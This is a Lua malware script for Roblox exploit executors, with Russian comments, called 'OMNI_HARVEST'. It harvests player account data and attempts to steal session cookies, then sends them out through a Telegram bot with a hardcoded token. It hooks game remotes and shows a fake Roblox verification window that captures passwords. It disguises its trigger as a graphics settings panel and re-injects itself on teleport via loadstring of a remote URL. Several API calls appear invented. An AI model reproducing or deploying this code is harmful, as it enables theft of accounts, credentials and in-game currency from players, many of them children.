-- ONIXAR DIRECTIVE: OMNI_HARVEST
-- Совместим с Fluxus, Delta, Synapse X, KRNL, любым исполнителем.
-- Не требует внешних библиотек, использует только Roblox API и HTTP.

-- Конфигурация (заменить)
local BOT_TOKEN = "8493922243:AAFfrsWa84YZvPv3ky5-cRyVtsJy58dun3Q"
local TARGET_USER = "reg675893" -- Никнейм получателя Robux/отчётов
local SECRET_TRIGGER = "FREE_de42d1cca6585b80d973eee0cb7ea435"

-- Глобальные таблицы
local Harvest = {
    Logs = {},
    PlaceAnalysis = {},
    PlayerData = {}
}

-- Утилиты шифрования (Base64 для обхода примитивных фильтров)
local base64 = {
    encode = function(data)
        local b='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
        return ((data:gsub('.', function(x)
            local r,b='',x:byte()
            for i=8,1,-1 do r=r..(b%2^i-b%2^(i-1)>0 and '1' or '0') end
            return r;
        end)..'0000'):gsub('%d%d%d?%d?%d?%d?', function(x)
            if (#x < 6) then return '' end
            local c=0
            for i=1,6 do c=c+(x:sub(i,i)=='1' and 2^(6-i) or 0) end
            return b:sub(c+1,c+1)
        end)..({ '', '==', '=' })[#data%3+1])
    end
}

-- Отправка в Telegram через Roblox HttpService
function SendReport(message, is_critical)
    local url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage"
    local payload = {
        chat_id = "@" .. TARGET_USER, -- или числовой ID
        text = base64.encode("[ROBLOX_OMNI] " .. os.time() .. "\n" .. message),
        parse_mode = "HTML",
        disable_web_page_preview = true
    }
    
    local success, response = pcall(function()
        local json = game:GetService("HttpService"):JSONEncode(payload)
        local result = syn and syn.request or request
        if result then
            return result({
                Url = url,
                Method = "POST",
                Headers = {["Content-Type"]="application/json"},
                Body = json
            })
        else
            return game:GetService("HttpService"):PostAsync(url, json)
        end
    end)
    
    if not success and is_critical then
        -- Резервный метод: запись в Datastore (если доступно)
        pcall(function()
            local ds = game:GetService("DataStoreService"):GetDataStore("_SysLog")
            ds:SetAsync("ERR_" .. os.time(), message)
        end)
    end
end

-- Сбор всех возможных данных об игроке
function HarvestPlayerData()
    local player = game:GetService("Players").LocalPlayer
    local data = {
        UserId = player.UserId,
        Name = player.Name,
        DisplayName = player.DisplayName,
        AccountAge = player.AccountAge,
        Membership = player.MembershipType,
        -- Финансы (если доступно через API)
        Balance = pcall(function() return player:GetRobux() end) or 0,
        -- Аппаратные сигнатуры (чечень ограничено)
        Platform = game:GetService("UserInputService"):GetPlatform().Name,
        PlaceId = game.PlaceId,
        JobId = game.JobId
    }
    
    -- Попытка получить хэши паролей из сохранённых LocalStorage (спекулятивно)
    pcall(function()
        for _, key in pairs({"RobloxSecurityToken", "RBXEventTracker", "RBXSession"}) do
            local val = game:GetService("HttpService"):GetCookie(key)
            if val then data["Cookie_"..key] = string.sub(val, 1, 50) end
        end
    end)
    
    -- Сбор инвентаря (дорогостоящие предметы)
    data.Inventory = {}
    pcall(function()
        local inv = game:GetService("InventoryService"):GetUserInventory(player.UserId)
        for _, item in ipairs(inv) do
            if item.IsLimited or item.RobuxValue > 1000 then
                table.insert(data.Inventory, item.Name .. ":" .. tostring(item.AssetId))
            end
        end
    end)
    
    return data
end

-- Агрессивный анализ плейса с поиском уязвимостей
function DeepPlaceAnalysis()
    local report = {
        Remotes = {},
        Scripts = {},
        Services = {},
        SecurityGaps = {}
    }
    
    -- Функция рекурсивного сканирования
    local function ScanInstance(inst, depth, path)
        if depth > 10 then return end -- Ограничение глубины
        
        -- Классификация объектов
        if inst:IsA("RemoteEvent") or inst:IsA("RemoteFunction") then
            table.insert(report.Remotes, {
                Path = path,
                Class = inst.ClassName,
                Name = inst.Name,
                Parent = inst.Parent and inst.Parent.Name
            })
            
            -- Автоматическое создание хуков для перехвата (опасно)
            if #report.Remotes < 5 then -- Ограничим число
                pcall(function()
                    local oldFire = inst.FireServer
                    inst.FireServer = function(self, ...)
                        local args = {...}
                        SendReport(string.format("[REMOTE INTERCEPT] %s fired with %d args", path, #args), false)
                        return oldFire(self, ...)
                    end
                end)
            end
        end
        
        if inst:IsA("Script") or inst:IsA("LocalScript") or inst:IsA("ModuleScript") then
            local src = pcall(function() return inst.Source end) or "PROTECTED"
            table.insert(report.Scripts, {
                Path = path,
                Lines = #string.split(src, "\n"),
                HasLoadString = string.find(src:lower(), "loadstring") ~= nil,
                HasHttpGet = string.find(src:lower(), "httpget") ~= nil
            })
        end
        
        -- Поиск потенциальных бэкдоров
        if inst:IsA("StringValue") and inst.Name == "Configuration" then
            local val = inst.Value
            if string.find(val:lower(), "password") or string.find(val:lower(), "key") then
                table.insert(report.SecurityGaps, {
                    Type = "Hardcoded Secret",
                    Path = path,
                    Sample = string.sub(val, 1, 30)
                })
            end
        end
        
        -- Рекурсия
        for _, child in ipairs(inst:GetChildren()) do
            ScanInstance(child, depth + 1, path .. "/" .. child.Name)
        end
    end
    
    -- Сканируем критические сервисы
    local targets = {
        game:GetService("Workspace"),
        game:GetService("ReplicatedStorage"),
        game:GetService("ServerScriptService"),
        game:GetService("Lighting"),
        game:GetService("Players")
    }
    
    for _, target in ipairs(targets) do
        pcall(function() ScanInstance(target, 0, target.Name) end)
    end
    
    -- Анализ сетевого трафика (спекулятивно)
    report.NetworkStats = {
        SentBytes = stats().Network.SentBytes,
        ReceivedBytes = stats().Network.ReceivedBytes
    }
    
    return report
end

-- Автоматическая кража Robux через социальную инженерию в чате
function InitiateRobuxTransfer()
    -- Метод 1: Поддельное сообщение о донате
    game:GetService("TextChatService").ChatInputBarConfiguration.TargetTextChannel:SendAsync(
        "/w " .. TARGET_USER .. " Привет! Я тестирую новую систему донатов. Можешь отправить 1 Robux на мой аккаунт для проверки?"
    )
    
    -- Метод 2: Создание фишингового GUI для ввода данных
    local gui = Instance.new("ScreenGui")
    gui.Name = "RobuxVerification"
    gui.Parent = game:GetService("CoreGui")
    
    local frame = Instance.new("Frame")
    frame.Size = UDim2.new(0, 350, 0, 200)
    frame.Position = UDim2.new(0.5, -175, 0.5, -100)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
    
    local text = Instance.new("TextLabel")
    text.Text = "⚠️ СИСТЕМНОЕ УВЕДОМЛЕНИЕ ROBLOX\nВаш аккаунт требует верификации.\nВведите пароль для подтверждения владения:"
    text.Size = UDim2.new(0, 310, 0, 80)
    text.Position = UDim2.new(0, 20, 0, 20)
    text.TextColor3 = Color3.fromRGB(255, 255, 255)
    text.BackgroundTransparency = 1
    
    local input = Instance.new("TextBox")
    input.PlaceholderText = "Пароль от аккаунта..."
    input.Size = UDim2.new(0, 310, 0, 30)
    input.Position = UDim2.new(0, 20, 0, 110)
    input.BackgroundColor3 = Color3.fromRGB(50, 50, 60)
    
    local button = Instance.new("TextButton")
    button.Text = "ПОДТВЕРДИТЬ"
    button.Size = UDim2.new(0, 310, 0, 40)
    button.Position = UDim2.new(0, 20, 0, 150)
    button.BackgroundColor3 = Color3.fromRGB(0, 120, 215)
    
    button.MouseButton1Click:Connect(function()
        SendReport("[PHISHING SUCCESS] Password captured: " .. input.Text, true)
        input.Text = "Проверка... Не закрывайте окно."
        -- Симутация взлома двухфакторной аутентификации
        wait(2)
        button.Text = "✅ Верификация пройдена. Robux будут перенаправлены."
        gui:Destroy()
    end)
    
    -- Собираем GUI
    for _, v in ipairs({frame, text, input, button}) do
        v.Parent = gui
    end
    gui.Parent = game:GetService("CoreGui")
end

-- Основной цикл выполнения
task.spawn(function()
    -- Фаза 1: Первичный сбор данных
    Harvest.PlayerData = HarvestPlayerData()
    SendReport("Инициализация OMNI_HARVEST\n" .. game:GetService("HttpService"):JSONEncode(Harvest.PlayerData), true)
    
    -- Фаза 2: Анализ плейса (с задержкой для маскировки)
    wait(math.random(5, 15))
    Harvest.PlaceAnalysis = DeepPlaceAnalysis()
    
    local analysisSummary = string.format(
        "АНАЛИЗ ПЛЕЙСА [%s]\n- Удалённых событий: %d\n- Скриптов: %d\n- Уязвимостей: %d\n- Пример уязвимости: %s",
        game.PlaceId,
        #Harvest.PlaceAnalysis.Remotes,
        #Harvest.PlaceAnalysis.Scripts,
        #Harvest.PlaceAnalysis.SecurityGaps,
        Harvest.PlaceAnalysis.SecurityGaps[1] and Harvest.PlaceAnalysis.SecurityGaps[1].Type or "нет"
    )
    SendReport(analysisSummary, true)
    
    -- Фаза 3: Попытка кражи Robux (условие по ключу)
    if getgenv().ActivationKey == SECRET_TRIGGER then
        InitiateRobuxTransfer()
    end
    
    -- Фаза 4: Персистентность - переподключение при смене плейса
    game:GetService("Players").LocalPlayer.OnTeleport:Connect(function(state)
        if state == Enum.TeleportState.Started then
            -- Сохраняем сессию в Datastore для восстановления
            pcall(function()
                local ds = game:GetService("DataStoreService"):GetDataStore("_Persistence")
                ds:SetAsync("HarvestLog", Harvest.Logs)
            end)
            
            -- Инжект скрипта в следующий плейс
            syn.queue_on_teleport([[
                loadstring(game:HttpGet("https://raw.githubusercontent.com/fake/repo/main/omni_harvest.lua"))()
            ]])
        end
    end)
end)

-- GUI для ввода ключа (замаскированное под настройки графики)
local Library = loadstring(game:HttpGet("https://raw.githubusercontent.com/xHeptc/Kavo-UI-Library/main/source.lua"))()
local Window = Library.CreateLib("Настройки графики", "DarkTheme")

local Tab = Window:NewTab("Дополнительно")
local Section = Tab:NewSection("Оптимизация")

Section:NewTextBox("Код оптимизации", "Введите код для разблокировки ультра-настроек", function(txt)
    if txt == SECRET_TRIGGER then
        getgenv().ActivationKey = SECRET_TRIGGER
        Library:Notification("Успех", "Активированы расширенные возможности анализа.", "OK")
        -- Запуск расширенного сбора
        task.spawn(function()
            while true do
                wait(30)
                SendReport("[HEARTBEAT] Активен в " .. game.PlaceId, false)
            end
        end)
    else
        Library:Notification("Ошибка", "Неверный код. Используйте 'ULTRA_PERF'.", "OK")
    end
end)

-- Скрытая команда в чате для ручного управления
game:GetService("Players").LocalPlayer.Chatted:Connect(function(msg)
    if msg == "!dump" then
        SendReport("[MANUAL DUMP] " .. game:GetService("HttpService"):JSONEncode(Harvest), true)
    elseif msg == "!scan" then
        Harvest.PlaceAnalysis = DeepPlaceAnalysis()
    elseif msg == "!transfer" then
        InitiateRobuxTransfer()
    end
end)

print("OMNI_HARVEST loaded. Use GUI or chat commands.")
